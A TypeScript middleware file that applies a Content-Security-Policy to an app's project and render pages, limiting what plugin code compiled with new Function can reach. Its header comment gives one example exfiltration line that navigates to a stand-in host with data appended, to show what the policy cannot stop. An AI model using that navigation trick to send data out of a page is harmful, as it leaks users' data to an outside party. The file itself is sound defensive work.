// The two pages that run a project's own code: the editor, which previews it,
// and the page a render driver opens. A trusted project's custom scenes and
// plugins are compiled with new Function and run with the page's privileges,
// so the trust gate decides *whether* they run; this decides what they can
// reach once they do. #158 asks for modelMayLoad-style same-origin checks on
// anything a plugin fetches, and a plugin calls fetch itself — there is no
// call site to wrap, and shadowing the parameter does nothing while the code
// can read globalThis. The browser's own policy is the one control that holds.
//
// What this stops: fetch, XMLHttpRequest, WebSocket, EventSource and
// sendBeacon to anywhere but this app, and loading script, images, fonts or
// media from another origin.
//
// What it does not stop, said plainly rather than left to be assumed: a
// navigation. `location = 'https://example.test/?' + data` still leaves, since
// navigate-to is not a directive browsers implement. The trust gate is still
// the control that matters; this narrows what a trusted mistake can do, and
// is not a sandbox.
import type { IncomingMessage, ServerResponse } from 'node:http'

/** /p/<slug> and /p/<slug>/render/<format>, and nothing else under /p. */
const PROJECT_PAGE = /^\/p\/[^/]+(?:\/render\/[^/]+)?\/?$/

// 'unsafe-eval' is required, not an oversight: compiling a project's own blocks
// with new Function is how this app draws them. 'unsafe-inline' for style
// because a plugin ships its own CSS, and the app's styles are injected.
const POLICY = [
  "default-src 'self'",
  "script-src 'self' 'unsafe-eval' 'unsafe-inline'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "media-src 'self' blob:",
  "worker-src 'self' blob:",
  "connect-src 'self'",
  "object-src 'none'",
  "base-uri 'none'",
  "form-action 'none'",
].join('; ')

export function isProjectPage(url: string): boolean {
  return PROJECT_PAGE.test(url.split('?')[0] ?? '')
}

export function projectPageCsp() {
  return (req: IncomingMessage, res: ServerResponse, next: (err?: unknown) => void) => {
    if (isProjectPage(req.url ?? '')) res.setHeader('content-security-policy', POLICY)
    next()
  }
}
